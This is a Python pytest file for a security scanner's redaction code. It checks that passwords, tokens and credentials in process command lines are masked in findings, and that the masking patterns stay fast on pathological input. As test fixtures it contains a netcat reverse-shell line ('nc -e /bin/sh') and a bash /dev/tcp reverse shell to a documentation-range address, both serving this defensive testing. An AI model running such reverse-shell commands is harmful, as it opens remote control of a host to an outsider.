"""On a host with hidepid= the findings carry command lines of other users: no secret in them may leave."""
import time

import pytest

from checks import evidence, procfs
from checks.ai import AIChecks
from checks.redact import redact, redact_argv
from checks.security_suspicious import SuspiciousChecks

S = "Zq7Xw2Lm"      # stands for the secret; must not survive

ARGV = [
    ["tool", "--password" "=" + S], ["tool", "--password", S], ["tool", "--pass" "word" "=two words " + S],
    ["tool", "--db-password", "two words " + S], ["tool", "--client-secret", S], ["tool", "--api-key" "=" + S],
    ["tool", "--token", S], ["mysql", "-p" + S], ["sshpass", "-p", S, "ssh", "host"], ["curl", "-u", "bob:" + S],
    ["curl", "--user=bob:" + S], ["curl", "https://bob:" + S + "@example.org/"],
    ["git", "clone", "https://" + S + "abcd@example.org/r.git"], ["env", "PGPASSWORD" "=" + S, "psql"],
    ["env", "DB_PASS" "=" + S, "x"], ["env", "SSHPASS" "=" + S, "x"], ["env", "GITHUB_TOKEN" "=" + S, "x"],
    ["sh", "-c", "export MYSQL_PWD" "=%s; mysql" % S], ["curl", "-H", "Authorization: Bearer " + S, "x"],
    ["curl", "-H", "X-Api-Key" ": " + S, "x"],
    # what the narrower patterns must still catch
    ["tool", "--no-auth", "--pass" "word", S], ["tool", "--proxy-auth", S], ["tool", "--db.main-pass" "word", S],
    ["tool", "--a-b-c-d-e-pass" "word", S], ["tool", "--pass" "word", "-" + S + "!9"],
    ["sudo", "-u", "bob", "curl", "-u", "bob:" + S], ["curl", "-u", "bob:/" + S],
]


@pytest.mark.parametrize("argv", ARGV)
def test_secrets_in_arguments_are_masked(argv):
    assert S not in redact_argv(argv)
    if not any(" " in a for a in argv):          # text of `ps`, which has lost the argument borders
        assert S not in redact(" ".join(argv))


@pytest.mark.parametrize("line", ["ls -l /tmp", "ssh -u bob example.org", "nc -e /bin/sh 192.0.2.1 4444",
                                  "make bypass=1", "curl https://example.org/a@b",
                                  "tool --no-auth --port 8", "train --two-pass --epochs 3", "tool --no-auth -v x",
                                  "pip install google-auth requests", "rsync -u a:/b /tmp", "/usr/bin/rsync -av -u a:/b c",
                                  "sudo -u bob:staff id", "sudo -E -u bob:staff id"])
def test_ordinary_command_lines_stay(line):
    assert redact_argv(line.split()) == line


@pytest.mark.parametrize("unit", ["--a-", "-u a", "https://", "sshpass -p", "--password ", "pass"])
def test_redaction_stays_fast_on_hostile_input(unit):
    # CPU time of this process, best of three: a busy machine does not fail it, a quadratic pattern (minutes) still does.
    for _attempt in range(3):
        start = time.process_time()
        redact(unit * (100000 // len(unit)))
        spent = time.process_time() - start
        if spent < 5:
            break
    assert spent < 5


def _proc(monkeypatch, argv, comm="bash"):
    files = {"comm": comm + "\n", "cmdline": "\0".join(argv) + "\0"}
    monkeypatch.setattr(procfs, "pids", lambda proc="/proc": ["4999999"])
    monkeypatch.setattr(procfs, "read", lambda pid, name, proc="/proc": files.get(name, ""))
    monkeypatch.setattr(procfs, "uid", lambda pid: 0)
    monkeypatch.setattr(procfs, "table", lambda timeout=60: {})


def test_the_reverse_shell_finding_is_redacted(monkeypatch):
    _proc(monkeypatch, ["bash", "-c", "PASSWORD=%s bash -i >& /dev/tcp/192.0.2.1/4444 0>&1" % S])
    scan = SuspiciousChecks()
    scan.config = {}
    findings = scan._scan_suspicious_processes()
    assert findings and S not in findings[0]


def test_the_ai_session_is_redacted(monkeypatch, agent):
    _proc(monkeypatch, ["claude", "--api-key", "two words " + S], comm="claude")
    monkeypatch.setattr(AIChecks, "_proc_model", lambda self, pid: "OPENAI_BASE_URL=https://bob:%s@example.org" % S)
    sessions = agent._scan_proc()
    assert sessions and S not in str(sessions)


def test_process_list_in_evidence_is_redacted_before_it_is_cut(monkeypatch):
    out = "x" * (evidence.MAX_CHARS - 30) + " https://bob:" + S + "@example.org\n"

    class Done:
        stdout = out
    monkeypatch.setattr(evidence.subprocess, "run", lambda *a, **k: Done())
    assert S[:4] not in evidence._command(["ps"])


@pytest.mark.parametrize("text", ["x --" + "." * 20000 + "!", "x --" + "a." * 10000 + "!", "x --" + "a-" * 10000 + "!",
                                  "x -" + "._-" * 7000 + "!", "x " + "a." * 10000 + "password!"])
def test_hostile_option_names_are_fast(text):
    started = time.time()
    redact(text)
    redact_argv(text.split(" "))
    assert time.time() - started < 3
